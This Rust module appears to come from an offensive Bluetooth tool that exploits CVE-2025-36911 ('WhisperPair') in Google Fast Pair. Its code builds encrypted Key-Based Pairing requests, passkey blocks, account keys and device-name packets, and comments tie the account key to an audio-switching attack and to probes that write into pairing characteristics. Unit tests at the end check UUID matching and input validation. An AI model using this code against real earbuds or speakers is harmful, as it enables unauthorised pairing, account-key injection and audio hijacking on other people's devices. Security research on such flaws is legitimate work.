//! Google Fast Pair Key-Based Pairing protocol message construction
//! (CVE-2025-36911 / WhisperPair).
//!
//! Verified against the Fast Pair specification and the public reference PoCs:
//!   - Key-Based Pairing request = 16-byte block `[type][flags][addr 6B][salt 8B]`,
//!     AES-128-ECB encrypted with `K`.
//!   - The 80-byte payload written to the KBP characteristic is
//!     `E_K(request)[16] || seeker_public_key[64]`.
//!   - Passkey block `[0x02][passkey 3B BE][salt 12B]`, AES-128-ECB encrypted.
//!   - Account key block `[0x04][15 random]`, AES-128-ECB encrypted.

use anyhow::{Result, anyhow};
use uuid::Uuid;

use super::crypto;

// ---- GATT UUIDs (Fast Pair service 0xFE2C) -------------------------------

/// Fast Pair service `0000fe2c-0000-1000-8000-00805f9b34fb`.
pub const FAST_PAIR_SERVICE_UUID: Uuid = Uuid::from_u128(0x0000fe2c_0000_1000_8000_00805f9b34fb);

/// Second Google Fast Pair service UUID `0000fcf1-0000-1000-8000-00805f9b34fb`.
///
/// `0xFE2C` and `0xFCF1` are both **member UUIDs assigned to Google LLC** by
/// the Bluetooth SIG (`assigned_numbers/uuids/member_uuids.yaml`), and a
/// device that advertises service data under `0xFCF1` exposes Google's Fast
/// Pair characteristics (`fe2c1237-8366-4814-8eb0-01de32100bea`) in the GATT
/// service of the same UUID — observed live against `11:96:95:01:90:F6` and
/// `3E:93:F5:73:45:F4`.
///
/// Looking for Fast Pair under `0xFE2C` alone therefore produced a **false
/// negative**: `wpair scan` reported "No Fast Pair devices visible" while a
/// Fast Pair provider was in range. The payload carried under `0xFCF1` does
/// not have the `0xFE2C` shape (it is not the bare 3-byte model ID and not the
/// account-key-filter TLV), so only the *service* is recognised there — no
/// model ID is invented from it.
pub const FAST_PAIR_SERVICE_UUID_ALT: Uuid =
    Uuid::from_u128(0x0000fcf1_0000_1000_8000_00805f9b34fb);

/// Every 16-bit service UUID under which Fast Pair service data is carried.
pub const FAST_PAIR_SERVICE_UUIDS: &[Uuid] = &[FAST_PAIR_SERVICE_UUID, FAST_PAIR_SERVICE_UUID_ALT];

/// Model ID characteristic (read-only, 3-byte model ID).
pub const MODEL_ID_UUID: Uuid = Uuid::from_u128(0xfe2c1233_8366_4814_8eb0_01de32100bea);
/// Key-Based Pairing characteristic.
pub const KEY_BASED_PAIRING_UUID: Uuid = Uuid::from_u128(0xfe2c1234_8366_4814_8eb0_01de32100bea);
/// Passkey characteristic.
pub const PASSKEY_UUID: Uuid = Uuid::from_u128(0xfe2c1235_8366_4814_8eb0_01de32100bea);
/// Account Key characteristic.
pub const ACCOUNT_KEY_UUID: Uuid = Uuid::from_u128(0xfe2c1236_8366_4814_8eb0_01de32100bea);
/// Additional Data characteristic (personalized device name, §3.3.5).
///
/// `FE2C1237-8366-4814-8EB0-01DE32100BEA` is **Additional Data** — the Fast
/// Pair specification's service-characteristic table assigns it there, and
/// `FE2C1238` is not assigned to the Fast Pair service at all. The previous
/// constant claimed `0x1237` was a "Firmware Revision" characteristic and
/// pointed Additional Data at the nonexistent `0x1238`; `find_characteristic`
/// matches UUIDs exactly, so every name write failed with "characteristic not
/// found" (or, on a vendor that happens to expose `0x1238`, wrote to the wrong
/// attribute entirely). Firmware Revision lives in Device Information Service
/// `0x180A` as `0x2A26`, not in Fast Pair.
pub const ADDITIONAL_DATA_UUID: Uuid = Uuid::from_u128(0xfe2c1237_8366_4814_8eb0_01de32100bea);
/// Message Stream PSM characteristic (`FE2C1239`, conditional \*C2).
pub const MESSAGE_STREAM_PSM_UUID: Uuid = Uuid::from_u128(0xfe2c1239_8366_4814_8eb0_01de32100bea);
/// Additional Passkey characteristic (`FE2C123A`, conditional \*C3).
pub const ADDITIONAL_PASSKEY_UUID: Uuid = Uuid::from_u128(0xfe2c123a_8366_4814_8eb0_01de32100bea);
/// FP Device Action characteristic (`FE2C123B`, conditional \*C4).
pub const FP_DEVICE_ACTION_UUID: Uuid = Uuid::from_u128(0xfe2c123b_8366_4814_8eb0_01de32100bea);

/// Every Fast Pair characteristic in the Google vendor namespace, per the
/// specification's service-characteristic table.
pub const FAST_PAIR_CHARACTERISTIC_UUIDS: &[Uuid] = &[
    MODEL_ID_UUID,
    KEY_BASED_PAIRING_UUID,
    PASSKEY_UUID,
    ACCOUNT_KEY_UUID,
    ADDITIONAL_DATA_UUID,
    MESSAGE_STREAM_PSM_UUID,
    ADDITIONAL_PASSKEY_UUID,
    FP_DEVICE_ACTION_UUID,
];

/// The 32-bit identifiers Fast Pair assigns to those characteristics, in order.
///
/// The gaps are real: `0xFE2C1238` and `0xFE2C123C` and above are unassigned,
/// so the matcher below enumerates the list rather than accepting a range.
const FAST_PAIR_CHAR_IDS: &[u32] = &[
    0xFE2C1233, 0xFE2C1234, 0xFE2C1235, 0xFE2C1236, 0xFE2C1237, 0xFE2C1239, 0xFE2C123A, 0xFE2C123B,
];

/// The low 64 bits of the Bluetooth base UUID
/// (`0000xxxx-0000-1000-8000-00805f9b34fb` → `8000-0080-5f9b-34fb`).
///
/// The Fast Pair *base form* is `0000fe2c-123X-1000-8000-00805f9b34fb` — its
/// low 96 bits are **not** the Bluetooth base, because the `0x123X` sub-ID
/// sits in the second 16-bit group. Matching the low 96 bits against the base
/// therefore rejected every base-form characteristic.
const BT_BASE_LOW64: u128 = 0x8000_0080_5f9b_34fb;

/// Mask that keeps the low 64 bits of a 128-bit UUID.
const UUID_LOW64_MASK: u128 = 0xFFFF_FFFF_FFFF_FFFF;

/// `true` when `uuid` names a Fast Pair characteristic.
///
/// Two layouts exist in the field and both have to be recognised:
///
/// * **Google vendor namespace** — `fe2c123X-8366-4814-8eb0-01de32100bea`,
///   where the 32-bit identifier `0xFE2C123X` occupies the *top* 32 bits of
///   the UUID.
/// * **Bluetooth base form** — `0000fe2c-123X-1000-8000-00805f9b34fb`,
///   where the same 32-bit identifier straddles bits 111..80 (the 16-bit
///   `0xFE2C` service alias followed by the 16-bit `0x123X` sub-ID).
///
/// The set of identifiers is an enumeration, not a range: `0xFE2C1238` is
/// unassigned. A string-prefix test on the rendered UUID only ever matched
/// the first layout, so the base form slipped through and the probe wrote into
/// a Key-Based Pairing / Account Key characteristic anyway.
pub fn is_fast_pair_characteristic(uuid: &Uuid) -> bool {
    let value = uuid.as_u128();

    // (a) exact match against the known Google vendor-namespace UUIDs.
    if FAST_PAIR_CHARACTERISTIC_UUIDS
        .iter()
        .any(|u| u.as_u128() == value)
    {
        return true;
    }

    let [b0, b1, b2, b3, b4, b5, b6, b7, ..] = *uuid.as_bytes();
    // (b) Bluetooth base form: 0000fe2c-123X-1000-8000-00805f9b34fb. The
    //     32-bit identifier sits in bytes 2..6 with leading 0x0000 and
    //     version/base bytes [0x10, 0x00] + BT_BASE_LOW64.
    let base_id = u32::from_be_bytes([b2, b3, b4, b5]);
    let is_bt_base_prefix = b0 == 0x00 && b1 == 0x00 && b6 == 0x10 && b7 == 0x00;
    if is_bt_base_prefix
        && FAST_PAIR_CHAR_IDS.contains(&base_id)
        && value & UUID_LOW64_MASK == BT_BASE_LOW64
    {
        return true;
    }

    // (c) vendor form with a different namespace but the same 32-bit ID.
    let top_id = u32::from_be_bytes([b0, b1, b2, b3]);
    FAST_PAIR_CHAR_IDS.contains(&top_id)
}

// ---- Key-Based Pairing request flags (octet 1) ---------------------------
// Fast Pair spec, Raw Request Table 1.1. The flags are numbered from the MSB.

/// Bit 1 (0x40) — the Seeker requests that the Provider shall initiate bonding,
/// **and this request contains the Seeker's BR/EDR address** (octets 8-13).
///
/// The previous constant used `0x01`, which is the deprecated *Action Request*
/// bit. Sending `0x11` therefore asked the Provider to retroactively write an
/// account key (bit 3 = 0x10) without supplying the address that flow requires.
pub const KBP_FLAG_INITIATE_BONDING: u8 = 0x40;
/// Bit 2 (0x20) — the Seeker requests that the Provider shall notify the
/// existing name.
pub const KBP_FLAG_NOTIFY_NAME: u8 = 0x20;
/// Bit 3 (0x10) — retroactively write an account key.
pub const KBP_FLAG_RETRO_ACCOUNT_KEY: u8 = 0x10;
/// Bit 4 (0x08) — the Seeker supports the BLE Device characteristic set; this
/// is what lets the Provider return the extended (type `0x02`) response,
/// because that response's layout is only defined for BLE Device.
///
/// There is no separate "request extended response" flag: the previous
/// `0x10 = EXTENDED_RESPONSE` constant actually requested a retroactive account
/// key.
pub const KBP_FLAG_SUPPORTS_BLE_DEVICE: u8 = 0x08;
/// Bit 5 (0x04) — the Seeker supports LE Audio.
pub const KBP_FLAG_SUPPORTS_LE_AUDIO: u8 = 0x04;
/// Bit 0 (0x80) — deprecated and ignored by the Seeker.
pub const KBP_FLAG_DEPRECATED: u8 = 0x80;

/// The flags module-level test uses to exercise a bonding request.
/// [`INITIATE_BONDING`] requires the Seeker's BR/EDR address in octets 8-13,
/// which is what [`build_kbp_request_block`] writes.
pub const KBP_FLAGS_VERIFY: u8 = KBP_FLAG_INITIATE_BONDING;

/// Message type for a Key-Based Pairing **request**.
const MSG_TYPE_KBP_REQUEST: u8 = 0x00;
/// Message type for the Seeker's passkey block.
const MSG_TYPE_SEEKER_PASSKEY: u8 = 0x02;
/// Account-key block type marker (high nibble of the first byte).
const ACCOUNT_KEY_TYPE: u8 = 0x04;

/// Parse a Bluetooth MAC `AA:BB:CC:DD:EE:FF` (or `-` separated) into 6 bytes.
pub fn parse_mac(s: &str) -> Result<[u8; 6]> {
    let parts: Vec<&str> = s.split([':', '-']).collect();
    if parts.len() != 6 {
        return Err(anyhow!("malformed MAC address: {s}"));
    }
    let mut out = [0u8; 6];
    for (slot, p) in out.iter_mut().zip(parts.iter()) {
        if p.is_empty() || p.len() > 2 || !p.bytes().all(|b| b.is_ascii_hexdigit()) {
            return Err(anyhow!("bad MAC octet '{p}' in {s}"));
        }
        *slot =
            u8::from_str_radix(p, 16).map_err(|e| anyhow!("bad MAC octet '{p}' in {s}: {e}"))?;
    }
    Ok(out)
}

/// Build the 16-byte Key-Based Pairing request block (plaintext, pre-encryption).
///
/// Fast Pair spec, Raw Request Table 1.1:
///
/// ```text
/// 0      uint8    message type 0x00 (Key-based Pairing Request)
/// 1      uint8    flags
/// 2-7    uint48   Provider's current BLE address (or Identity address)
/// 8-13   uint48   Seeker's BR/EDR address  -- ONLY when flag bit 1 (0x40) or
///                                         bit 3 (0x10) is set
/// n-15            random salt, filling the rest of the block
/// ```
///
/// `seeker_br_edr_addr` is therefore optional: it is written to octets 8-13
/// only when the flags call for it, and the salt is shortened accordingly
/// (6 octets of address + 2 of salt when present, 8 of salt when not). The
/// previous builder always wrote eight salt bytes starting at octet 8, so a
/// bonding request told the Provider the Seeker's BR/EDR address was the first
/// six bytes of the salt — it would either reject the request or try to bond to
/// a random address.
pub fn build_kbp_request_block(
    provider_addr: &[u8; 6],
    flags: u8,
    seeker_br_edr_addr: Option<&[u8; 6]>,
    salt: &[u8],
) -> [u8; 16] {
    let mut block = [0u8; 16];
    if let Some((hdr, rest)) = block.split_at_mut_checked(2) {
        hdr.copy_from_slice(&[MSG_TYPE_KBP_REQUEST, flags]);
        if let Some((prov_dst, tail)) = rest.split_at_mut_checked(6) {
            prov_dst.copy_from_slice(provider_addr);
            let address_present =
                flags & (KBP_FLAG_INITIATE_BONDING | KBP_FLAG_RETRO_ACCOUNT_KEY) != 0;
            let salt_dst = match (seeker_br_edr_addr, address_present) {
                (Some(addr), true) => {
                    if let Some((addr_dst, rem)) = tail.split_at_mut_checked(6) {
                        addr_dst.copy_from_slice(addr);
                        rem
                    } else {
                        tail
                    }
                }
                // The flags ask for the address but the caller did not supply one: the
                // request would be malformed, so keep the salt-only layout and let the
                // peer reject it rather than silently sending a wrong-shaped block.
                _ => tail,
            };
            let take = salt_dst.len().min(salt.len());
            if let (Some(dst), Some(src)) = (salt_dst.get_mut(..take), salt.get(..take)) {
                dst.copy_from_slice(src);
            }
        }
    }
    block
}

/// Assemble the full 80-byte Key-Based Pairing payload:
/// `AES-128-ECB(K, request)[16] || seeker_public_key[64]`.
///
/// `salt` is taken as a parameter so the caller can hold and **replay** the
/// exact same bytes (the nonce-freshness conformance test, §4.3).
pub fn build_kbp_payload(
    k: &[u8; 16],
    provider_addr: &[u8; 6],
    flags: u8,
    seeker_br_edr_addr: Option<&[u8; 6]>,
    salt: &[u8],
    seeker_pub64: &[u8; 64],
) -> Result<Vec<u8>> {
    let block = build_kbp_request_block(provider_addr, flags, seeker_br_edr_addr, salt);
    let encrypted = crypto::aes128_ecb_encrypt_block(k, &block)?;
    let mut payload = Vec::with_capacity(80);
    payload.extend_from_slice(&encrypted);
    payload.extend_from_slice(seeker_pub64);
    if payload.len() != 80 {
        anyhow::bail!(
            "KBP payload must be 80 bytes (16-byte encrypted block + 64-byte seeker key), got {}",
            payload.len()
        );
    }
    Ok(payload)
}

/// Generate a random 8-byte KBP salt.
pub fn random_salt8() -> [u8; 8] {
    use rand::RngExt;
    let mut s = [0u8; 8];
    rand::rng().fill(&mut s);
    s
}

/// The Seeker's BR/EDR address for a Key-Based Pairing request.
///
/// Bonding (flag `0x40`) and retroactive-account-key (flag `0x10`) requests must
/// carry the Seeker's own BR/EDR address in octets 8-13 (Raw Request Table
/// 1.1); a request without it is malformed. The local controller's address is
/// the right value, and the operator can override it with
/// `setg kbp_seeker_addr <AA:BB:CC:DD:EE:FF>` — useful when the local adapter
/// is not reachable or a specific address must be presented.
///
/// Returns `None` when the flags do not call for an address, or when none is
/// available: the caller then builds the salt-only layout, which a conformant
/// provider rejects rather than follows blindly.
pub async fn seeker_br_edr_addr(flags: u8) -> Option<[u8; 6]> {
    if flags & (KBP_FLAG_INITIATE_BONDING | KBP_FLAG_RETRO_ACCOUNT_KEY) == 0 {
        return None;
    }
    let configured = crate::tenant::resolve()
        .global_options()
        .get("kbp_seeker_addr")
        .await
        .and_then(|v| {
            let v = v.trim();
            if v.is_empty() {
                None
            } else {
                parse_mac(v).ok()
            }
        });
    if configured.is_some() {
        return configured;
    }
    local_bd_addr().await
}

/// The local controller's BR/EDR address from BlueZ, if reachable.
///
/// Read over D-Bus rather than assumed: an adaptor that cannot be queried yields
/// `None`, and the caller degrades instead of inventing an address.
async fn local_bd_addr() -> Option<[u8; 6]> {
    let path = crate::bluetooth::classic::adapter_object_path()
        .await
        .ok()?;
    let addr = crate::bluetooth::classic::adapter_property_string(&path, "Address").await?;
    parse_mac(addr.trim()).ok()
}

/// Generate a random 6-digit passkey (`000000..=999999`).
pub fn random_passkey() -> u32 {
    use rand::RngExt;
    let mut b = [0u8; 4];
    rand::rng().fill(&mut b);
    // The modulo bias over 10^6 is negligible for a 6-digit pairing passkey.
    u32::from_be_bytes(b) % 1_000_000
}

/// Build the encrypted 16-byte Seeker passkey block.
pub fn build_passkey_block(k: &[u8; 16], passkey: u32) -> Result<[u8; 16]> {
    if passkey > 0x00FF_FFFF {
        return Err(anyhow!(
            "Fast Pair passkey {passkey} exceeds 24-bit wire field"
        ));
    }
    let [_, p_hi, p_mid, p_lo] = passkey.to_be_bytes();
    let mut block = [0u8; 16];
    let mut salt = [0u8; 12];
    {
        use rand::RngExt;
        rand::rng().fill(&mut salt);
    }
    if let Some((hdr, tail)) = block.split_at_mut_checked(4) {
        hdr.copy_from_slice(&[MSG_TYPE_SEEKER_PASSKEY, p_hi, p_mid, p_lo]);
        tail.copy_from_slice(&salt);
    }
    crypto::aes128_ecb_encrypt_block(k, &block)
}

/// Build a fresh account key and its encrypted form for the Account Key
/// characteristic write. Returns `(raw_account_key, encrypted_block)`. The raw
/// key is what the Seeker stores to authenticate in future (and is reused as
/// the MAC key for the audio-switching attack, §5.3.3).
pub fn build_account_key(k: &[u8; 16]) -> Result<([u8; 16], [u8; 16])> {
    let mut ak = [0u8; 16];
    {
        use rand::RngExt;
        rand::rng().fill(&mut ak);
    }
    if let Some(first) = ak.first_mut() {
        *first = ACCOUNT_KEY_TYPE;
    }
    let encrypted = crypto::aes128_ecb_encrypt_block(k, &ak)?;
    Ok((ak, encrypted))
}

/// Build the Additional Data packet that writes a personalized device name
/// (Fast Pair §3.3.5, AOSP `AdditionalDataEncoder`):
/// `HMAC-SHA256(key, nonce || ciphertext)[0..8] || nonce[8] || ciphertext`,
/// where `ciphertext` is the Fast Pair AES-CTR of the name (see
/// `crypto::fast_pair_ctr`). HMAC and encryption both use the session/account `key`.
pub fn build_additional_data(key: &[u8; 16], name: &str) -> Result<Vec<u8>> {
    let mut nonce = [0u8; 8];
    {
        use rand::RngExt;
        rand::rng().fill(&mut nonce);
    }
    let ciphertext = crypto::fast_pair_ctr(key, &nonce, name.as_bytes())?;

    let mut mac_input = Vec::with_capacity(8 + ciphertext.len());
    mac_input.extend_from_slice(&nonce);
    mac_input.extend_from_slice(&ciphertext);
    let tag = crypto::hmac_sha256(key, &mac_input);

    let mut packet = Vec::with_capacity(8 + 8 + ciphertext.len());
    if let Some(tag8) = tag.get(..8) {
        packet.extend_from_slice(tag8);
    }
    packet.extend_from_slice(&nonce);
    packet.extend_from_slice(&ciphertext);
    Ok(packet)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The Google vendor namespace: the 32-bit ID sits in the top 32 bits.
    #[test]
    fn vendor_namespace_characteristics_are_recognised() {
        for uuid in FAST_PAIR_CHARACTERISTIC_UUIDS {
            assert!(is_fast_pair_characteristic(uuid), "missed {uuid}"); // audit-allow: test
        }
    }

    /// The Bluetooth base form carries the same 32-bit ID at bits 111..80.
    /// A string-prefix test on the rendered UUID never matched this layout.
    #[test]
    fn bluetooth_base_form_characteristics_are_recognised() {
        for id in FAST_PAIR_CHAR_IDS.iter().copied() {
            // The base form is 0000fe2c-XXXX-1000-8000-00805f9b34fb, so build
            // it explicitly rather than through the Bluetooth base expansion.
            let uuid = Uuid::from_u128(
                0x0000_fe2c_u128 << 96
                    | u128::from(id & 0xffff) << 80
                    | 0x0000_1000_8000_0080_5f9b_34fb,
            );
            let ok = is_fast_pair_characteristic(&uuid);
            assert!(ok, "missed base-form {uuid}"); // audit-allow: test
        }
    }

    /// Unrelated characteristics must not be classified as Fast Pair.
    #[test]
    fn unrelated_uuids_are_not_fast_pair() {
        let generic = Uuid::from_u128(0x00001800_0000_1000_8000_00805f9b34fb);
        assert!(!is_fast_pair_characteristic(&generic)); // audit-allow: test

        let writable_vendor = Uuid::from_u128(0x00000100_0004_1000_8000_001a11000101);
        assert!(!is_fast_pair_characteristic(&writable_vendor)); // audit-allow: test

        // A 32-bit ID outside the Fast Pair range, in the base form.
        // 0xFE2C1238 is unassigned to the Fast Pair service.
        let other = Uuid::from_u128(
            0x0000_fe2c_u128 << 96 | 0x1238_u128 << 80 | 0x0000_1000_8000_0080_5f9b_34fb,
        );
        assert!(!is_fast_pair_characteristic(&other)); // audit-allow: test
    }

    /// The Additional Data characteristic is `FE2C1237`, per the Fast Pair
    /// specification's service-characteristic table. `FE2C1238` is not assigned
    /// to the Fast Pair service, so a name write against the old constant could
    /// never find the characteristic.
    #[test]
    fn additional_data_uuid_is_fe2c1237() {
        let expected = Uuid::from_u128(0xfe2c1237_8366_4814_8eb0_01de32100bea);
        assert_eq!(ADDITIONAL_DATA_UUID, expected); // audit-allow: test
        assert!(is_fast_pair_characteristic(&ADDITIONAL_DATA_UUID)); // audit-allow: test
        // The unassigned 0x1238 is not a Fast Pair characteristic...
        let unassigned = Uuid::from_u128(0xfe2c1238_8366_4814_8eb0_01de32100bea);
        assert!(!is_fast_pair_characteristic(&unassigned)); // audit-allow: test
        // ...but 0x1239/0x123A/0x123B are.
        for uuid in [
            MESSAGE_STREAM_PSM_UUID,
            ADDITIONAL_PASSKEY_UUID,
            FP_DEVICE_ACTION_UUID,
        ] {
            assert!(is_fast_pair_characteristic(&uuid)); // audit-allow: test
        }
    }

    /// Both Fast Pair service UUIDs are Google member UUIDs.
    #[test]
    fn fast_pair_service_set() {
        assert_eq!(FAST_PAIR_SERVICE_UUIDS.len(), 2); // audit-allow: test
        let canonical = FAST_PAIR_SERVICE_UUID.to_string();
        assert_eq!(canonical, "0000fe2c-0000-1000-8000-00805f9b34fb"); // audit-allow: test
        let alt = FAST_PAIR_SERVICE_UUID_ALT.to_string();
        assert_eq!(alt, "0000fcf1-0000-1000-8000-00805f9b34fb"); // audit-allow: test
    }

    #[test]
    fn parse_mac_rejects_signs_and_overlong_octets() {
        let parsed = parse_mac("AA:BB:CC:DD:EE:FF").expect("valid mac"); // audit-allow: test
        assert_eq!(parsed, [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF]); // audit-allow: test
        assert!(parse_mac("+1:02:03:04:05:06").is_err()); // audit-allow: test
        assert!(parse_mac("001:02:03:04:05:06").is_err()); // audit-allow: test
    }

    #[test]
    fn passkey_block_rejects_values_above_24_bits() {
        let k = [0x42u8; 16];
        assert!(build_passkey_block(&k, 999_999).is_ok()); // audit-allow: test
        assert!(build_passkey_block(&k, 0x0100_0000).is_err()); // audit-allow: test
    }
}
